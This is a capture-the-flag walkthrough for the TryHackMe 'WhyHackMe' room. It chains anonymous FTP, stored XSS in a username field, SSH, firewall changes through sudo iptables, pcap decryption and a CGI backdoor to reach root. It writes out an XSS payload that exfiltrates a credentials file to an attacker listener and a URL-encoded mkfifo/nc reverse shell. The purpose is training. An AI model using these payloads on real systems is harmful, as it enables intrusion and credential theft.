# WhyHackMe

![113 WhyHackMe](../assets/whyhackme.jpg)

- **Room:** https://tryhackme.com/room/whyhackme
- **Difficulty:** Medium
- **Duration:** 30 min
- **Type:** Challenge — Linux boot-to-root machine; user flag and root flag
- **Creator:** Not stated on the room page
- **Official description:** "A combo of compromising and analysis for security enthusiasts."

## Learning objectives

- Enumerate services and use anonymous FTP information disclosure.
- Test every input field independently for stored XSS — the username field, not the comment field, is the vulnerable one.
- Abuse blind stored XSS in an admin-bot context to reach a localhost-only resource (SSRF via XSS).
- Exfiltrate data to an attacker-controlled HTTP listener.
- SSH with leaked credentials and enumerate sudo rights.
- Abuse `sudo iptables` to unblock a firewalled port.
- Analyse a leftover pcap and decrypt TLS with a recovered private key (Wireshark/tshark).
- Replay a hidden CGI backdoor request for RCE as `www-data`, then escalate through blanket `NOPASSWD: ALL` sudo.

## Tools used

`nmap`, `ftp`/`sftp`, `gobuster`, `curl`, Python `http.server`, `nc` listener, `ssh`, `iptables`, Wireshark / `tshark`, `wget`.

## Diagrams

### Attack chain

```mermaid
flowchart LR
    A["Anonymous FTP<br/>update.txt"] --> B["Hint: 127.0.0.1/dir/pass.txt"]
    B --> C["Stored XSS<br/>in username field"]
    C --> D["Admin bot on localhost<br/>fetches pass.txt"]
    D --> E["Exfiltration to attacker listener<br/>jack credentials"]
    E --> F["SSH as jack<br/>user.txt"]
    F --> G["sudo iptables<br/>unblock port 41312"]
    G --> H["capture.pcap + apache.key<br/>decrypt TLS"]
    H --> I["CGI backdoor 5UP3r53Cr37.py<br/>RCE as www-data"]
    I --> J["sudo NOPASSWD ALL<br/>root.txt"]
```

*Diagram: compromise and analysis alternate — XSS gets credentials, firewall and pcap analysis reveal the backdoor. Diagram created for this writeup.*

### Why the XSS inherits localhost access

```mermaid
sequenceDiagram
    participant Attacker
    participant Blog as Blog (port 80)
    participant Bot as Admin bot (127.0.0.1)
    participant Secret as /dir/pass.txt
    Attacker->>Blog: Register with script payload as username
    Attacker->>Blog: Post a comment
    Bot->>Blog: Poll /blog.php from localhost
    Blog-->>Bot: Unsanitised username executes
    Bot->>Secret: fetch http://127.0.0.1/dir/pass.txt
    Secret-->>Bot: jack credentials
    Bot->>Attacker: Exfiltrate to attacker listener
```

*Diagram: the payload runs in the admin bot's browser on the server itself, so "localhost-only" stops being a boundary. Diagram created for this writeup.*

## Methodology

### 1. Recon

```bash
nmap -T4 -n -sC -sV -Pn -p- <MACHINE_IP>
```

- `21/tcp` FTP vsftpd 3.0.3 — anonymous login allowed, contains `update.txt`
- `22/tcp` SSH OpenSSH 8.2p1 Ubuntu
- `80/tcp` HTTP Apache 2.4.41 (Ubuntu), title "Welcome!!"
- `41312/tcp` filtered — remember this port; it matters later

```bash
gobuster dir -u http://<MACHINE_IP>/ -w common.txt -x md,js,html,php,py,css,txt,bak -t 50
```

Finds `/blog.php`, `/cgi-bin/` (403), `/config.php`, `/dir` (403), `/login.php`, `/register.php`, `/server-status` (403). A 403 on `/dir` — not 404 — confirms something exists there but is restricted.

### 2. Anonymous FTP hint

```bash
ftp <MACHINE_IP>        # user: anonymous, blank password
ftp> get update.txt
cat update.txt
```

The note says the old user `mike` was removed after a compromise, and the new account's credentials are at `127.0.0.1/dir/pass.txt` — "only accessible by localhost, so nobody else can view it". That is the challenge: find something on the server that will fetch it for you.

### 3. Blind stored XSS — username field, not comment

The blog at `/blog.php` requires login to comment, and an admin comment says comments are monitored — an admin bot reviews them. Test both fields:

- Comment field: HTML-encoded. `<script>alert(1)</script>` renders as text. Safe.
- **Username field: rendered unescaped** next to your comments. Vulnerable.

```bash
curl -s -X POST http://<MACHINE_IP>/register.php \
  --data-urlencode 'username=<script>alert(1)</script>' \
  --data-urlencode 'password=<pass>'
# log in with that username, post a comment, and the script is stored on the page
```

Weaponise it: the payload should fetch the localhost-only file and send it to your listener. Start a listener first (`python3 -m http.server 5555`), then register with a username like:

```html
<script>fetch("http://127.0.0.1/dir/pass.txt").then(r=>r.text()).then(t=>fetch("http://<ATTACKER_IP>:5555?q="+t,{mode:"no-cors"}))</script>
```

Log in, post any comment, and wait — the bot polls roughly once a minute from `127.0.0.1` (HeadlessChrome, referer `http://127.0.0.1/blog.php`), proving the localhost context. Your listener receives:

```text
jack:WhyIsMyPasswordSoStrongIDK
```

(An externally hosted `pwn.js` doing the same fetch and exfiltrating base64 also works. A cookie stealer is the wrong target — fetch `pass.txt` directly.)

### 4. SSH as jack — user flag

```bash
ssh jack@<MACHINE_IP>    # password: WhyIsMyPasswordSoStrongIDK
id                       # uid=1001(jack)
cat ~/user.txt
```

**Answer — user flag: Verify in lab** (`cat ~/user.txt` as jack; redacted in public walkthroughs).

### 5. `sudo iptables` — unblock port 41312

```bash
sudo -l
# User jack may run: (ALL : ALL) /usr/sbin/iptables
```

Note: this prompts for jack's password — it is **not** NOPASSWD. Inspect and remove the drop rule for the filtered port from recon:

```bash
sudo /usr/sbin/iptables -L -n -v --line-numbers
# Chain INPUT rule 1: DROP tcp dpt:41312

sudo /usr/sbin/iptables -R INPUT 1 -p tcp -m tcp --dport 41312 -j ACCEPT
# (flushing all rules with -F and ACCEPT policies also works)

curl -k https://<MACHINE_IP>:41312/
# 403 Forbidden, Apache — plain HTTP complains about speaking HTTP to an SSL port
```

### 6. `/opt/urgent.txt` and the pcap

```bash
ls -la /opt              # capture.pcap, urgent.txt
cat /opt/urgent.txt
```

The note explains: after a hack, files were placed in `/usr/lib/cgi-bin/` that even root cannot remove, the pcap in `/opt` should help fix the server, and the attacker's backdoor access was temporarily blocked with iptables — the rule you just removed. Copy `capture.pcap` and the TLS private key `/etc/apache2/certs/apache.key` to your machine (sftp or a Python HTTP server on the target), then decrypt:

- Wireshark: Edit → Preferences → Protocols → TLS → RSA keys list → add `apache.key`, or
- tshark:

```bash
tshark -r capture.pcap -o "tls.keys_list:<MACHINE_IP>,41312,http,apache.key" \
  -Y "http" -T fields -e http.request.method -e http.request.uri
```

The decrypted traffic reveals the backdoor and its static credentials:

```text
GET /cgi-bin/5UP3r53Cr37.py?key=48pfPHUrj4pmHzrC&iv=VZukhsCo8TlTXORN&cmd=id
GET /cgi-bin/5UP3r53Cr37.py?key=48pfPHUrj4pmHzrC&iv=VZukhsCo8TlTXORN&cmd=ls%20-al
# response: uid=33(www-data) gid=1003(h4ck3d)
```

### 7. RCE through the CGI backdoor

```bash
curl -k -s 'https://<MACHINE_IP>:41312/cgi-bin/5UP3r53Cr37.py?key=48pfPHUrj4pmHzrC&iv=VZukhsCo8TlTXORN&cmd=id'
# uid=33(www-data) gid=1003(h4ck3d)

nc -lvnp 4444
curl -k -s 'https://<MACHINE_IP>:41312/cgi-bin/5UP3r53Cr37.py?key=48pfPHUrj4pmHzrC&iv=VZukhsCo8TlTXORN&cmd=rm%20%2Ftmp%2Ff%3Bmkfifo%20%2Ftmp%2Ff%3Bcat%20%2Ftmp%2Ff%7C%2Fbin%2Fbash%20-i%202%3E%261%7Cnc%20<ATTACKER_IP>%204444%20%3E%2Ftmp%2Ff'
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### 8. Root via `www-data` sudo

```bash
sudo -l
# User www-data may run: (ALL : ALL) NOPASSWD: ALL

sudo bash
whoami                   # root
cat /root/root.txt
```

**Answer — root flag: Verify in lab** (`cat /root/root.txt` after `sudo bash` as www-data; redacted in public walkthroughs).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is the user flag? | Verify in lab — `cat ~/user.txt` as `jack` after SSH with the exfiltrated credentials |
| 1 | What is the root flag? | Verify in lab — `cat /root/root.txt` after `sudo bash` as `www-data` |

Note: Verification — slug `whyhackme`, Medium difficulty and 30 min duration verified against the completed-room card; description and the two questions verified against the official room page. Caveats: both flag values are redacted in public walkthroughs, so they are marked Verify in lab with retrieval commands. The full chain — ports, FTP hint, XSS field, jack's password, iptables rule, pcap, backdoor path, key `48pfPHUrj4pmHzrC` and IV `VZukhsCo8TlTXORN` — agrees across two walkthroughs. Jack's `sudo iptables` requires his password (only `www-data` has NOPASSWD), despite one walkthrough summary claiming otherwise. A MySQL password in `/var/www/html/config.php` is a single-source dead end and is not needed.

## Key takeaways

- **"Localhost-only" is not a trust boundary** if an admin or bot browser on the server renders attacker content — XSS in that context inherits `127.0.0.1` access.
- **Test every field independently.** The comment was encoded; the username was not. Output encoding must be consistent everywhere user data is rendered.
- **Anonymous FTP and hint files disclose protected paths.** The whole chain started from `update.txt`.
- **`sudo` on network-control binaries is firewall control.** `iptables` via sudo let a low-privilege user expose a deliberately blocked backdoor port.
- **Leftover forensic artefacts hand over the keys.** A pcap plus the server's TLS private key revealed the backdoor path and its static key/IV.
- **Blanket `NOPASSWD: ALL` for a web user collapses defence in depth** — one web RCE became root in a single command.

## Sources

- Official room: https://tryhackme.com/room/whyhackme
